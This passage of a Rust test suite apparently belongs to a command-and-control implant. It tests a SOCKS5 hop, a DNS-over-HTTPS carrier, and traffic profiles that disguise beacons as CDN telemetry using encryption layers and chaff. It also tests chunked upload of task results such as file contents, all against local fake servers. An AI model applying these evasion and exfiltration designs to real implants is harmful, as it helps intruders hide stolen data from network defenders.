        assert_eq!((u.as_slice(), p.as_slice()), (b"suser".as_slice(), b"spass".as_slice()));
        sock.write_all(&[1, 0]).await.unwrap();
        let mut req = [0u8; 4];
        sock.read_exact(&mut req).await.unwrap();
        assert_eq!((req[0], req[1], req[3]), (5, 1, 1));
        let mut ip = [0u8; 4];
        sock.read_exact(&mut ip).await.unwrap();
        let mut port = [0u8; 2];
        sock.read_exact(&mut port).await.unwrap();
        let taddr = std::net::SocketAddr::from((ip, u16::from_be_bytes(port)));
        assert_eq!(taddr, target_addr);
        let mut dst = tokio::net::TcpStream::connect(taddr).await.unwrap();
        sock.write_all(&[5, 0, 0, 1, 127, 0, 0, 1, 0, 0]).await.unwrap();
        let _ = tokio::io::copy_bidirectional(&mut sock, &mut dst).await;
    });
    let sproxy = crate::proxy::ProxyConfig::parse(&format!("socks5h://suser:spass@{socks_proxy_addr}")).unwrap();
    let mut sstream = crate::proxy::dial_stream(&target_addr.to_string(), false, None, Some(&sproxy)).await.unwrap();
    sstream.write_all(b"socks5-echo").await.unwrap();
    let mut sbuf = [0u8; 11];
    sstream.read_exact(&mut sbuf).await.unwrap();
    assert_eq!(&sbuf, b"socks5-echo");
}

#[tokio::test]
async fn doh_carrier_against_fake_rfc8484_server() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut head = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            head.push(b[0]);
            if head.len() >= 4 && &head[head.len() - 4..] == b"\r\n\r\n" { break; }
        }
        let text = String::from_utf8_lossy(&head).to_string();
        assert!(text.starts_with("POST /dns-query HTTP/1.1"));
        assert!(text.to_ascii_lowercase().contains("content-type: application/dns-message"));
        let cl = text
            .lines()
            .find_map(|l| l.split_once(':').filter(|(k, _)| k.eq_ignore_ascii_case("content-length")).map(|(_, v)| v.trim().parse::<usize>().unwrap()))
            .unwrap();
        let mut body = vec![0u8; cl];
        sock.read_exact(&mut body).await.unwrap();
        let (id, frame) = crate::dohwire::decode_query(&body).unwrap();
        assert_eq!(frame[0], 2); // poll action frame
        let tlen = u16::from_be_bytes([frame[1], frame[2]]) as usize;
        assert_eq!(&frame[3..3 + tlen], b"tid-doh");
        let mut reply = vec![0u8];
        reply.extend_from_slice(b"doh-reply");
        let resp_body = crate::dohwire::encode_response(id, &reply).unwrap();
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/dns-message\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            resp_body.len()
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        sock.write_all(&resp_body).await.unwrap();
    });
    let http = reqwest::Client::builder().danger_accept_invalid_certs(true).build().unwrap();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("doh+http://{addr}/dns-query"),
        transport: "doh".into(),
        priority: 0,
    };
    let (out, status) = carrier.post(&http, &ep, "/v1/poll", b"poll".to_vec(), Some("tid-doh"), None).await.expect("doh carrier");
    assert_eq!(status, 200);
    assert_eq!(out, b"doh-reply");
    srv.await.unwrap();
}

#[test]
fn client_builds_with_tls_fingerprint_and_socks_proxy() {
    let raw = serde_json::json!({
        "listener_id": "l-1", "implant_uuid": "imp-1", "key_id": "k1",
        "server_url": "http://127.0.0.1:8080",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "sleep_sec": 1, "jitter_pct": 10,
        "proxy_url": "socks5h://user:pass@127.0.0.1:1080",
        "tls_fingerprint": {"alpn": ["http/1.1"], "min_version": "1.2", "server_name": "sni.example"}
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    let client = crate::client::Client::new(cfg).expect("client with proxy and fingerprint");
    assert_eq!(client.sleep_sec, 1);
    let mut cfg_edge = ImplantConfig {
        listener_id: "l".into(), implant_uuid: "i".into(), key_id: "k".into(),
        server_url: "http://127.0.0.1:8080".into(),
        private_key: b64(&[1u8; 32]), server_public_key: b64(&[2u8; 32]),
        ..Default::default()
    };
    cfg_edge.edge = Some(crate::config::EdgeClientConfig { gate_key: b64(&[3u8; 32]), profiles: vec![] });
    assert!(crate::client::Client::new(cfg_edge).is_err());
}

fn shaping_test_profile() -> crate::shaping::Profile {
    crate::shaping::parse_profile(
        br#"{"hosts":["127.0.0.1","metrics.cdn-edge-example.com"],"methods":["POST"],"paths":["/v2/ingest/events"],"gate":{"token_in":"header","token_header":"X-Request-Trace","token_prefix":"tr-","window_sec":120},"upstream":{"extra_fields":{"app":"desktop-sync"}},"downstream":{"extra_fields":{"ok":true}},"chaff":{"min_bytes":8,"max_bytes":24,"alphabet":"alnum_lower"}}"#,
    )
    .expect("profile")
}

#[test]
fn shaping_profile_gate_token_and_round_trip() {
    let mut p = shaping_test_profile();
    assert_eq!(p.gate.skew_slices, 1);
    assert_eq!(p.upstream.payload_field, "meta");
    assert_eq!(p.downstream.payload_field, "cursor");
    let key = vec![0x33u8; 32];
    let listener = "01LISTENER";
    let secret = b"opaque L2 ciphertext bytes \x00\xff";
    let now_secs = 1_800_000_000i64;
    let req = crate::shaping::encode_request(&p, &key, listener, 2, secret, now_secs * 1000).unwrap();
    assert_eq!((req.method.as_str(), req.path.as_str(), req.host.as_str()), ("POST", "/v2/ingest/events", "127.0.0.1"));
    let token = req.header.get("X-Request-Trace").expect("gate token header");
    assert!(token.starts_with("tr-") && token.len() == 3 + 48);
    assert!(!req.body.windows(secret.len()).any(|w| w == secret));
    let fields: serde_json::Value = serde_json::from_slice(&req.body).unwrap();
    assert_eq!(fields["app"], "desktop-sync");
    assert!(fields.get("ts").is_some());
    let pad = fields["pad"].as_str().unwrap();
    assert!(pad.len() >= 8 && pad.len() <= 24);
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 2, token, now_secs).is_some());
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 2, token, now_secs + 120).is_some());
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 2, token, now_secs + 600).is_none());
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 3, token, now_secs).is_none());
    assert!(crate::shaping::verify_gate_token(&p, &[0x44u8; 32], listener, 2, token, now_secs).is_none());
    assert_eq!(crate::shaping::decode_request_payload(&p, &req.body).unwrap(), secret);
    let (status, headers, resp_body) = crate::shaping::encode_response(&p, secret, now_secs).unwrap();
    assert_eq!(status, 200);
    assert_eq!(headers.get("Content-Type").map(String::as_str), Some("application/json; charset=utf-8"));
    assert!(!resp_body.windows(secret.len()).any(|w| w == secret));
    assert_eq!(crate::shaping::decode_response_payload(&p, &resp_body).unwrap(), secret);

    // Query token placement.
    p.gate.token_in = "query".into();
    p.gate.token_param = "trace".into();
    p.methods.push("GET".into());
    p.normalize().unwrap();
    let qreq = crate::shaping::encode_request(&p, &key, "listener", 1, b"cipher", now_secs * 1000).unwrap();
    assert!(qreq.query.starts_with("trace=") && !qreq.header.contains_key("X-Request-Trace"));
    let token = qreq.query.split('=').nth(1).unwrap();
    let decoded_token: String = url::form_urlencoded::parse(qreq.query.as_bytes()).map(|(_, v)| v.to_string()).next().unwrap();
    assert!(crate::shaping::verify_gate_token(&p, &key, "listener", 1, &decoded_token, now_secs).is_some());
    assert!(token.starts_with("tr-"));
    assert!(p.host_allowed("127.0.0.1:9443"));
    assert!(p.host_allowed("METRICS.CDN-EDGE-EXAMPLE.COM."));
    assert!(!p.host_allowed("evil.example"));
}

#[test]
fn shaping_transforms_encodings_placements_and_validation() {
    let key = vec![0x11u8; 32];
    let secret = [b"opaque noise payload \x00\xff".as_slice(), &vec![b'x'; 200]].concat();
    let raw = serde_json::json!({
        "hosts": ["edge.example"], "methods": ["POST"], "paths": ["/sync"],
        "gate": {"token_in":"header","token_header":"X-Trace","token_prefix":"tr-","window_sec":120},
        "upstream": {
            "encoding":"hex",
            "transforms":[
                {"type":"gzip"},
                {"type":"xor","key":"a1b2c3"},
                {"type":"xchacha20","key":hex::encode(&key)}
            ],
            "extra_fields":{"app":"agent"}
        },
        "downstream": {
            "encoding":"base64_std",
            "transforms":[{"type":"gzip"},{"type":"xchacha20","key":hex::encode(&key)}]
        },
        "chaff":{"min_bytes":4,"max_bytes":12,"alphabet":"hex_lower"}
    });
    let mut p: crate::shaping::Profile = serde_json::from_value(raw).unwrap();
    p.normalize().unwrap();
    let now = 1_800_000_000i64 * 1000;
    let req = crate::shaping::encode_request(&p, &key, "listener", 3, &secret, now).unwrap();
    assert!(!req.body.windows(secret.len()).any(|w| w == secret));
    let fields: serde_json::Value = serde_json::from_slice(&req.body).unwrap();
    assert!(fields.get("app").is_some());
    assert_eq!(crate::shaping::decode_request_payload(&p, &req.body).unwrap(), secret);
    // Tamper the xchacha20 shell: authenticated decrypt must fail.
    let mut tampered = fields.clone();
    let meta = tampered["meta"].as_str().unwrap().to_string();
    let repl = if meta.starts_with('0') { '1' } else { '0' };
    tampered["meta"] = serde_json::Value::String(format!("{repl}{}", &meta[1..]));
    let tampered_body = serde_json::to_vec(&tampered).unwrap();
    assert!(crate::shaping::decode_request_payload(&p, &tampered_body).is_err());
    let (status, headers, resp_body) = crate::shaping::encode_response(&p, &secret, 1_800_000_000).unwrap();
    assert_eq!(status, 200);
    assert_eq!(headers.get("Content-Type").map(String::as_str), Some("application/json; charset=utf-8"));
    assert_eq!(crate::shaping::decode_response_payload(&p, &resp_body).unwrap(), secret);

    // Form/template/raw placements.
    for (placement, template, encoding) in [
        ("form", "", "base64_std"),
        ("template", "user=agent&data={{payload}}&t={{ts}}&pad={{chaff}}&src={{extra:app}}", "base64url_nopad"),
        ("raw", "", "hex"),
    ] {
        let spec = serde_json::json!({
            "hosts":["h"],"methods":["POST"],"paths":["/p"],
            "gate":{"token_in":"header","token_header":"X-T","token_prefix":"tr-","window_sec":120},
            "upstream":{"placement":placement,"template":template,"encoding":encoding,
                        "extra_fields": if template.is_empty() { serde_json::json!({"app":"sync","v":2}) } else { serde_json::json!({"app":"agent"}) }},
            "downstream":{"placement":placement,"template":template,"encoding":encoding,
                          "extra_fields": if template.is_empty() { serde_json::json!({"ok":true}) } else { serde_json::json!({"app":"agent"}) }},
            "chaff":{"min_bytes":2,"max_bytes":6}
        });
        let mut p: crate::shaping::Profile = serde_json::from_value(spec).unwrap();
        p.normalize().unwrap();
        let req = crate::shaping::encode_request(&p, &[0x22u8; 32], "l", 1, b"payload bytes", now).unwrap();
        assert_eq!(crate::shaping::decode_request_payload(&p, &req.body).unwrap(), b"payload bytes");
        let (_, _, resp) = crate::shaping::encode_response(&p, b"payload bytes", 1_800_000_000).unwrap();
        assert_eq!(crate::shaping::decode_response_payload(&p, &resp).unwrap(), b"payload bytes");
        if placement == "form" {
            assert_eq!(p.upstream.content_type, "application/x-www-form-urlencoded");
            let body = String::from_utf8_lossy(&req.body);
            assert!(body.contains("meta=") && body.contains("pad=") && body.contains("ts=") && body.contains("v=2"));
        } else if placement == "template" {
            assert_eq!(p.upstream.content_type, "text/plain; charset=utf-8");
            assert!(String::from_utf8_lossy(&req.body).starts_with("user=agent&data="));
        } else {
            assert_eq!(p.upstream.content_type, "application/octet-stream");
            assert!(hex::decode(String::from_utf8_lossy(&req.body).trim()).is_ok());
        }
    }
    for bad in [
        r#"{"hosts":[]}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["no-slash"]}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"gate":{"window_sec":5}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"upstream":{"payload_field":"a","chaff_field":"a"}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"upstream":{"encoding":"rot13"}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"downstream":{"status_code":500}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"chaff":{"min_bytes":100,"max_bytes":10}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"upstream":{"placement":"template","template":"a={{payload}}&x={{extra:missing}}"}}"#,
    ] {
        assert!(crate::shaping::parse_profile(bad.as_bytes()).is_err(), "invalid profile accepted: {bad}");
    }
}

#[test]
fn config_edge_and_beacon_profiles_validate_and_normalize() {
    let profile = serde_json::json!({
        "hosts":["edge.example"],"methods":["POST","GET"],"paths":["/sync"]
    });
    let edge_cfg = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"https://edge.example",
        "edge":{"gate_key": b64(&[9u8; 32]), "profiles":[{"version":2,"spec":profile}]},
        "endpoints":[{"url":"https://edge.example/","transport":"edge","priority":0}]
    });
    let edge: ImplantConfig = serde_json::from_value(edge_cfg).unwrap();
    let client = crate::client::Client::new(edge).expect("edge client");
    assert_eq!(client.profile_version, 2);
    let beacon_cfg = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"ws://127.0.0.1:8080",
        "beacon_shaping":{"gate_key": b64(&[9u8; 32]), "version":0, "spec":{"hosts":["c.example"],"methods":["GET"],"paths":["/x"]}}
    });
    let beacon: ImplantConfig = serde_json::from_value(beacon_cfg).unwrap();
    let client = crate::client::Client::new(beacon).expect("beacon client");
    assert_eq!(client.profile_version, 1);
    // Both edge and beacon set is rejected.
    let both = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"http://127.0.0.1:8080",
        "edge":{"gate_key": b64(&[9u8; 32]), "profiles":[{"version":1,"spec":profile}]},
        "beacon_shaping":{"gate_key": b64(&[9u8; 32]), "spec":profile}
    });
    let cfg: ImplantConfig = serde_json::from_value(both).unwrap();
    assert!(crate::client::Client::new(cfg).is_err());
}

#[test]
fn shaping_canary_rollout_state_machine() {
    let base_spec = serde_json::json!({"hosts":["c.example"],"methods":["POST"],"paths":["/v1"]});
    let cfg_json = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"http://127.0.0.1:8080",
        "beacon_shaping":{"gate_key": b64(&[9u8; 32]), "version":1, "spec":base_spec}
    });
    let cfg: ImplantConfig = serde_json::from_value(cfg_json).unwrap();
    let mut client = crate::client::Client::new(cfg).expect("client");
    assert_eq!(client.profile_version, 1);
    let cand_spec = r#"{"hosts":["c.example"],"methods":["POST","GET"],"paths":["/v2"],"chaff":{"min_bytes":16,"max_bytes":32}}"#;
    let gate = vec![0x55u8; 32];
    let stage = pb::ShapingProfileDirective {
        rollout_id: "ro-1".into(), action: "STAGE".into(), listener_id: "l-1".into(),
        profile_id: "sync".into(), version: 2, spec_json: cand_spec.into(),
        gate_key: gate.clone(), probe_timeout_ms: 5000, max_failures: 2,
    };
    assert!(client.apply_shaping_directive(&stage).is_none());
    assert!(client.probe_due && client.has_staged_shaping() && !client.candidate_active());
    // Duplicate STAGE is ignored.
    assert!(client.apply_shaping_directive(&stage).is_none());

    // Invalid STAGE reports immediately without disturbing state.
    let mut bad = stage.clone();
    bad.rollout_id = "ro-bad".into();
    bad.spec_json = "{not-json}".into();
    let report = client.apply_shaping_directive(&bad).expect("invalid report");
    match report.body {
        Some(pb::control_message::Body::ShapingProbeResult(r)) => {
            assert!(!r.ok && r.error_code == "E_PROFILE_INVALID" && r.rollout_id == "ro-bad");
        }
        _ => panic!("expected shaping probe result"),
    }

    // First probe attempt fails -> baseline restored, retry scheduled.
    assert!(client.begin_probe_attempt());
    assert!(client.candidate_active());
    assert_eq!(client.profile_version, 2);
    let rep = client.finish_probe_failure(403, "blocked", "E_PROFILE_BLOCKED").expect("failure report");
    match rep.body {
        Some(pb::control_message::Body::ShapingProbeResult(r)) => {
            assert!(!r.ok && r.http_status == 403 && r.error_code == "E_PROFILE_BLOCKED" && r.attempts == 1);
        }
        _ => panic!("expected probe result"),
    }
    assert!(!client.candidate_active());
    assert_eq!(client.profile_version, 1);
    assert!(client.has_staged_shaping());
    assert!(client.probe_retry_after_report());
    client.after_poll_control();
    assert!(client.probe_due);
    // Second failure exhausts max_failures and clears local staging.
    assert!(client.begin_probe_attempt());
    let _ = client.finish_probe_failure(0, "timeout", "E_PROFILE_BLOCKED");
    assert!(!client.has_staged_shaping());
    assert!(!client.probe_due && !client.probe_retry_after_report());
    assert_eq!(client.profile_version, 1);

    // Fresh STAGE + success report + COMMIT promotes candidate permanently.
    let mut stage2 = stage.clone();
    stage2.rollout_id = "ro-2".into();
    assert!(client.apply_shaping_directive(&stage2).is_none());
    assert!(client.begin_probe_attempt());
    assert_eq!(client.probe_success_report(200).is_some(), true);
    let mut commit = stage2.clone();
    commit.action = "COMMIT".into();
    assert!(client.apply_shaping_directive(&commit).is_none());
    assert_eq!(client.profile_version, 2);
    assert!(!client.candidate_active() && !client.has_staged_shaping());
}

#[tokio::test]
async fn shaped_http_carrier_round_trip_against_fake_edge() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut profile = shaping_test_profile();
    // Query token verifies header/query plumbing and edge mode uses method/path/host.
    profile.gate.token_in = "header".into();
    let gate_key = vec![0x33u8; 32];
    let listener = "01LISTENER";
    let server_profile = profile.clone();
    let listener_for_server = listener.to_string();
    let gate_for_server = gate_key.clone();
    let listener_sock = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener_sock.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener_sock.accept().await.unwrap();
        let mut head = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            head.push(b[0]);
            if head.len() >= 4 && &head[head.len() - 4..] == b"\r\n\r\n" {
                break;
            }
        }
        let text = String::from_utf8_lossy(&head).to_string();
        assert!(text.starts_with("POST /v2/ingest/events HTTP/1.1"), "head={text}");
        let lower = text.to_ascii_lowercase();
        assert!(lower.contains("host: 127.0.0.1"), "head={text}");
        assert!(lower.contains("content-type: application/json"), "head={text}");
        let token = text
            .lines()
            .find_map(|l| {
                l.split_once(':')
                    .filter(|(k, _)| k.eq_ignore_ascii_case("x-request-trace"))
                    .map(|(_, v)| v.trim().to_string())
            })
            .expect("gate token header");
        let now_secs = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs() as i64;
        assert!(crate::shaping::verify_gate_token(&server_profile, &gate_for_server, &listener_for_server, 2, &token, now_secs).is_some());
        let cl = text
            .lines()
            .find_map(|l| {
                l.split_once(':')
                    .filter(|(k, _)| k.eq_ignore_ascii_case("content-length"))
                    .map(|(_, v)| v.trim().parse::<usize>().unwrap())
            })
            .unwrap();
        let mut body = vec![0u8; cl];
        sock.read_exact(&mut body).await.unwrap();
        let payload = crate::shaping::decode_request_payload(&server_profile, &body).unwrap();
        assert_eq!(payload, b"shaped-request-body");
        let (status, _headers, resp_body) = crate::shaping::encode_response(&server_profile, b"shaped-reply-body", now_secs).unwrap();
        assert_eq!(status, 200);
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            resp_body.len()
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        sock.write_all(&resp_body).await.unwrap();
    });
    let http = reqwest::Client::new();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("http://{addr}"),
        transport: "edge".into(),
        priority: 0,
    };
    let ctx = crate::carrier::ShapingCtx {
        profile: &profile,
        gate_key: &gate_key,
        listener_id: listener,
        version: 2,
        mode: crate::carrier::ShapingMode::Edge,
    };
    let (out, status) = carrier
        .post(&http, &ep, "/v1/handshake", b"shaped-request-body".to_vec(), None, Some(ctx))
        .await
        .expect("shaped carrier");
    assert_eq!(status, 200);
    assert_eq!(out, b"shaped-reply-body");
    srv.await.unwrap();
}

// ---------------------------------------------------------------------------
// Phase 3 blob/OOB data plane + byte limiter
// ---------------------------------------------------------------------------

fn blob_payload(n: usize) -> Vec<u8> {
    (0..n).map(|i| ((i * 17 + i / 5) % 251) as u8).collect()
}

fn blob_result(task_id: &str, payload: Vec<u8>) -> pb::TaskResult {
    pb::TaskResult {
        task_id: task_id.to_string(),
        error_code: pb::SemanticErrorCode::Ok as i32,
        payload,
        payload_type: "cyberstrike.v1.FileContentResult".to_string(),
        result_artifact_id: String::new(),
        completed_at: None,
        detail: "blob test".to_string(),
    }
}

fn test_blob_outbox() -> crate::blobout::BlobOutbox {
    let mut o = crate::blobout::BlobOutbox::new();
    o.chunk_size = 1024;
    o.threshold = 100;
    o.chunks_per_poll = 2;
    o
}

fn decode_chunk(frame: &pb::Frame) -> pb::BlobChunk {
    let h = frame.header.as_ref().expect("header");
    assert_eq!(h.r#type, pb::FrameType::Blob as i32);
    assert_eq!(h.priority, pb::FramePriority::Blob as i32);
    assert_eq!(h.payload_size as usize, frame.payload.len());
    pb::BlobChunk::decode(frame.payload.as_slice()).expect("chunk")
}

fn blob_init_of(cm: &pb::ControlMessage) -> pb::BlobInit {
    match cm.body.as_ref() {
        Some(pb::control_message::Body::BlobInit(i)) => i.clone(),
        _ => panic!("not blob init"),
    }
}

fn blob_finalize_of(cm: &pb::ControlMessage) -> pb::BlobFinalize {
    match cm.body.as_ref() {
        Some(pb::control_message::Body::BlobFinalize(f)) => f.clone(),
        _ => panic!("not blob finalize"),
    }
}

fn init_ack_cm(ack: pb::BlobInitAck) -> pb::ControlMessage {
    pb::ControlMessage { body: Some(pb::control_message::Body::BlobInitAck(ack)) }
}

fn blob_ack_cm(ack: pb::BlobAck) -> pb::ControlMessage {
    pb::ControlMessage { body: Some(pb::control_message::Body::BlobAck(ack)) }
}

fn finalize_ack_cm(ack: pb::BlobFinalizeAck) -> pb::ControlMessage {
    pb::ControlMessage { body: Some(pb::control_message::Body::BlobFinalizeAck(ack)) }
}

#[test]
fn blob_crc32_sha256_vectors_and_oob_seal() {
    assert_eq!(crate::blobout::crc32_ieee(b"123456789"), 0xCBF4_3926);
    assert_eq!(
        crate::blobout::sha256_hex(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    let key = [7u8; 32];
    let sealed = crate::blobout::seal_oob_chunk(&key, "tid-1", 2, b"secret-chunk").unwrap();
    assert_eq!(sealed.len(), 24 + 12 + 16);
    let opened = crate::blobout::open_oob_chunk(&key, "tid-1", 2, &sealed).unwrap();
    assert_eq!(opened, b"secret-chunk");
    // AAD binds transfer id and chunk index: swap/replay must fail.
    assert!(crate::blobout::open_oob_chunk(&key, "tid-2", 2, &sealed).is_err());
    assert!(crate::blobout::open_oob_chunk(&key, "tid-1", 1, &sealed).is_err());
    assert!(crate::blobout::open_oob_chunk(&[8u8; 32], "tid-1", 2, &sealed).is_err());
    assert!(crate::blobout::seal_oob_chunk(&[7u8; 16], "tid-1", 0, b"x").is_err());
}

#[test]
fn blob_outbox_streams_in_chunks_with_acks_and_finalize() {
    let mut o = test_blob_outbox();
    assert!(!o.should_stream(50));
    assert!(o.should_stream(101));
    let payload = blob_payload(2500); // 3 chunks: 1024 + 1024 + 452
    o.enqueue(blob_result("task-big", payload.clone()));
    let id = o.order[0].id.clone();
    assert_eq!(o.order[0].total_chunks, 3);
    o.enqueue(blob_result("task-big", payload.clone()));
    assert_eq!(o.order.len(), 1, "duplicate enqueue created a second transfer");
    assert!(o.pending());

    // First poll: only BLOB_INIT, no chunk frames yet.
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    let init = blob_init_of(&controls[0]);
    assert_eq!(init.transfer_id, id);
    assert_eq!(init.task_id, "task-big");
    assert_eq!(init.kind, "task_result");
    assert_eq!(init.total_bytes, payload.len() as i64);
    assert_eq!(init.chunk_size, 1024);
    assert_eq!(init.payload_type, "cyberstrike.v1.FileContentResult");
    assert_eq!(init.sha256, crate::blobout::sha256_hex(&payload));
    assert_eq!(init.detail, "blob test");
    assert_eq!(init.error_code, pb::SemanticErrorCode::Ok as i32);

    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        sack_bitmap: vec![0],
        ..Default::default()
    }));

    // Second poll: chunks 0 and 1 (chunks_per_poll=2).
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 2));
    for (i, f) in frames.iter().enumerate() {
        let chunk = decode_chunk(f);
        let start = i * 1024;
        let end = start + 1024;
        assert_eq!(chunk.transfer_id, id);
        assert_eq!(chunk.chunk_index as usize, i);
        assert_eq!(chunk.offset as usize, start);
        assert_eq!(chunk.data, payload[start..end]);
        assert_eq!(chunk.crc32, crate::blobout::crc32_ieee(&payload[start..end]));
        assert!(!chunk.last);
    }

    // Server acknowledges only chunk 0 (chunk 1 was lost).
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        sack_bitmap: vec![0x01],
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 2);
    let c1 = decode_chunk(&frames[0]);
    let c2 = decode_chunk(&frames[1]);
    assert_eq!((c1.chunk_index, c2.chunk_index), (1, 2));
    assert!(c2.last);
    assert_eq!(c2.data.len(), 452);
    assert_eq!(c2.offset, 2048);

    // All chunks acknowledged: BLOB_FINALIZE and no frames.
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        sack_bitmap: vec![0x07],
        ..Default::default()
    }));
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    let fin = blob_finalize_of(&controls[0]);
    assert_eq!(fin.transfer_id, id);
    assert_eq!(fin.sha256, crate::blobout::sha256_hex(&payload));
    assert!(fin.oob_key.is_empty());
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 0), "no duplicate finalize while waiting");

    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id,
        committed: true,
        artifact_id: crate::blobout::sha256_hex(&payload),
        state: "COMMITTED".into(),
        ..Default::default()
    }));
    assert!(o.order[0].committed);
    assert!(!o.pending());
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 0));
}

#[test]
fn blob_outbox_out_of_order_bitmap_dedup_and_transport_loss() {
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-ooo", payload.clone()));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        ..Default::default()
    }));
    // Server already has chunks 0 and 2 out of order; only chunk 1 is missing.
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        sack_bitmap: vec![0x05],
        chunk_size: 1024,
        total_chunks: 3,
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    assert_eq!(decode_chunk(&frames[0]).chunk_index, 1);

    // Dedup transfer: init ack says the artifact already exists, so no chunks
    // are sent and the outbox goes straight to finalize.
    let payload2 = blob_payload(2000);
    let sha2 = crate::blobout::sha256_hex(&payload2);
    o.enqueue(blob_result("task-dedup", payload2));
    let id2 = o.order[1].id.clone();
    let (controls, _) = o.collect();
    let init2 = controls.iter().map(blob_init_of).find(|i| i.transfer_id == id2).expect("init for dedup");
    assert_eq!(init2.task_id, "task-dedup");
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2.clone(),
        chunk_size: 1024,
        total_chunks: 2,
        dedup_hit: true,
        artifact_id: sha2.clone(),
        state: "INIT".into(),
        ..Default::default()
    }));
    let (controls, frames) = o.collect();
    for f in &frames {
        if f.header.as_ref().unwrap().task_id == "task-dedup" {
            panic!("dedup transfer sent a chunk frame");
        }
    }
    assert!(controls.iter().any(|cm| {
        matches!(cm.body.as_ref(), Some(pb::control_message::Body::BlobFinalize(f))
            if f.transfer_id == id2 && f.sha256 == sha2)
    }), "dedup transfer did not finalize");

    // Transport loss: unfinished transfers re-sync through BLOB_INIT.
    let mut o = test_blob_outbox();
    o.enqueue(blob_result("task-loss", payload.clone()));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 2);
    o.on_transport_lost();
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    assert_eq!(blob_init_of(&controls[0]).transfer_id, id);
    // Server says chunk 0 was stored before the drop.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "TRANSFERRING".into(),
        sack_bitmap: vec![0x01],
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 2);
    assert_eq!(decode_chunk(&frames[0]).chunk_index, 1);
    assert_eq!(decode_chunk(&frames[1]).chunk_index, 2);
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        sack_bitmap: vec![0x07],
